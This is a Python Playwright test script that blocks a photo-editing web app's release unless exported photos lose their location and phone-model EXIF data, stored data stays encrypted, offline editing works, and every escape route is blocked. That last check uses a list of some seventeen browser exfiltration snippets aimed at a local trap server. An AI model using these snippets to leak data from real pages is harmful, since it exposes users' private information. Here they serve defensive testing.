"""Stops a version from being published if it does not keep what it promises.

    npm run build && npx vite preview --port 4175 &
    python3 scripts/privacy.py

Opens the page as it is published, edits a photo that carries a place and a phone model, and checks that
nothing asks for anything outside, that what is kept cannot be read, that an attempt to leave is stopped, that
the photo comes out clean and that all of it also works with no connection.
"""
import base64
import io
import re
import socket
import tempfile
import threading
import urllib.request
from pathlib import Path

from PIL import Image
from playwright.sync_api import expect, sync_playwright

PAGE = 'http://localhost:4175/'
PHONE = 'iPhone 15 Pro Max'

# Every way a page has of sending something, tried from inside the page itself
OUT = 'http://127.0.0.1:4999/'
ESCAPES = {
    'fetch': "fetch(OUT, { mode: 'no-cors' }).catch(() => {})",
    'xhr': "const o = new XMLHttpRequest(); o.open('GET', OUT); o.send()",
    'image': 'new Image().src = OUT',
    'script': "const o = document.createElement('script'); o.src = OUT; document.head.append(o)",
    'frame': "const o = document.createElement('iframe'); o.src = OUT; document.body.append(o)",
    'socket': "new WebSocket(OUT.replace('http', 'ws'))",
    'beacon': "navigator.sendBeacon(OUT, 'foto')",
    'form': "const o = Object.assign(document.createElement('form'), { action: OUT, method: 'post' }); document.body.append(o); o.submit()",
    'style': "document.body.style.backgroundImage = `url(${OUT})`",
    'font': "new FontFace('x', `url(${OUT})`).load().catch(() => {})",
    'prefetch': "const o = document.createElement('link'); o.rel = 'prefetch'; o.href = OUT; document.head.append(o)",
    'events': 'new EventSource(OUT)',
    'video': "const o = document.createElement('video'); o.src = OUT; o.load()",
    'worker': 'new Worker(OUT)',
    'inside a worker': "new Worker(URL.createObjectURL(new Blob(['fetch(' + JSON.stringify(OUT) + ').catch(() => {}); new WebSocket(' + JSON.stringify(OUT.replace('http', 'ws')) + ')'])))",
    'popup': 'window.open(OUT)',
    'navigation': 'location.href = OUT',
}


class Trap:
    """A site that is not ours. It writes down whatever reaches it.

    Chrome may open an empty connection before it applies the policy; what counts is that nothing is said through it.
    """

    def __init__(self):
        self.aHeard = []
        self.oSocket = socket.create_server(('127.0.0.1', 4999))
        threading.Thread(target=self.wait, daemon=True).start()

    def wait(self):
        while True:
            threading.Thread(target=self.listen, args=(self.oSocket.accept()[0],), daemon=True).start()

    def listen(self, oCaller):
        oCaller.settimeout(5)
        try:
            if aSaid := oCaller.recv(400):
                self.aHeard.append(aSaid.split(b'\r\n')[0].decode(errors='replace'))
            oCaller.sendall(b'HTTP/1.1 200 OK\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok')
        except OSError:
            pass
        oCaller.close()


def make_photo() -> str:
    oExif = Image.Exif()
    oExif[0x0110] = PHONE
    oExif[0x8825] = {1: 'N', 2: (40.0, 29.0, 0.0), 3: 'W', 4: (3.0, 42.0, 0.0)}
    sPath = Path(tempfile.mkdtemp()) / 'foto.jpg'
    Image.linear_gradient('L').resize((1600, 1200)).convert('RGB').save(sPath, exif=oExif)
    assert PHONE.encode() in sPath.read_bytes()
    return str(sPath)


def edit_photo(oPage, sPhoto: str) -> bytes:
    oPage.get_by_label('Foto: abrir una foto').set_input_files(sPhoto)
    oPage.get_by_role('slider', name='Exposición').fill('30')
    oPage.get_by_role('button', name='Exportar').click()
    oSave = oPage.get_by_role('button', name='Guardar JPG')
    expect(oSave).to_be_enabled(timeout=120_000)
    with oPage.expect_download() as oWait:
        oSave.click()
    oPage.get_by_role('button', name='Guardar y volver al menú').click()
    return Path(oWait.value.path()).read_bytes()


# Everything that is kept in the device, as it is kept
KEPT = """async () => {
  const oBase = await new Promise((fnDone) => { const o = indexedDB.open('offrame'); o.onsuccess = () => fnDone(o.result) })
  let sAll = ''
  for (const s of ['cards', 'projects', 'pictures']) {
    const aKept = await new Promise((fnDone) => { const o = oBase.transaction(s).objectStore(s).getAll(); o.onsuccess = () => fnDone(o.result) })
    for (const o of aKept) sAll += s + new TextDecoder('latin1').decode(o.data)
  }
  const oKey = await new Promise((fnDone) => { const o = oBase.transaction('keys').objectStore('keys').get('main'); o.onsuccess = () => fnDone(o.result) })
  const bKeyOut = await crypto.subtle.exportKey('raw', oKey.key).then(() => true, () => false)
  oBase.close()
  return { all: sAll + JSON.stringify({ ...localStorage }), keyOut: bKeyOut }
}"""


with sync_playwright() as p:
    oBrowser = p.chromium.launch(executable_path='/usr/bin/google-chrome', args=['--no-sandbox', '--enable-unsafe-swiftshader'])
    oContext = oBrowser.new_context()
    # Everything that the page asks for, whether it gets an answer or not
    aLeft = []
    oContext.on('request', lambda oRequest: aLeft.append(oRequest.url))
    outside = lambda: [sUrl for sUrl in aLeft if not sUrl.startswith((PAGE, 'blob:', 'data:'))]
    oPage = oContext.new_page()
    oPage.goto(PAGE)
    sPhoto = make_photo()

    aOut = edit_photo(oPage, sPhoto)
    oExif = Image.open(io.BytesIO(aOut)).getexif()
    assert not oExif.get_ifd(0x8825) and 0x0110 not in oExif and PHONE.encode() not in aOut, 'The photo still says where or with what it was taken'
    assert not outside(), outside()
    print('Edits and exports without asking for anything outside, and the photo comes out clean')

    mKept = oPage.evaluate(KEPT)
    assert all(s in mKept['all'] for s in ('cards', 'projects', 'pictures')), 'Nothing was kept'
    assert not mKept['keyOut'], 'The key can be taken out'
    for sClue in (PHONE, 'JFIF', 'Exif', 'data:image', 'foto', 'layers', 'exposure'):
        assert sClue not in mKept['all'], f'What is kept can be read: {sClue}'
    print('What is kept in the device cannot be read')

    oTrap = Trap()
    urllib.request.urlopen(OUT + 'hola').read()
    assert oTrap.aHeard, 'The trap itself does not hear anything'
    oTrap.aHeard.clear()
    for sName, sTry in ESCAPES.items():
        oPage.evaluate(f"(OUT) => {{ try {{ {sTry} }} catch {{}} }}", OUT + sName)
        oPage.wait_for_timeout(400)
        assert not oTrap.aHeard, (sName, oTrap.aHeard)
        assert oPage.url == PAGE and len(oContext.pages) == 1, (sName, oPage.url)
    print('Stopped:', ', '.join(ESCAPES))

    oPage.evaluate('navigator.serviceWorker.ready')
    oPage.wait_for_timeout(1500)
    oContext.set_offline(True)
    oPage.reload()
    assert edit_photo(oPage, sPhoto)
    print('Edits and exports with no connection')
    oBrowser.close()
print('OK')
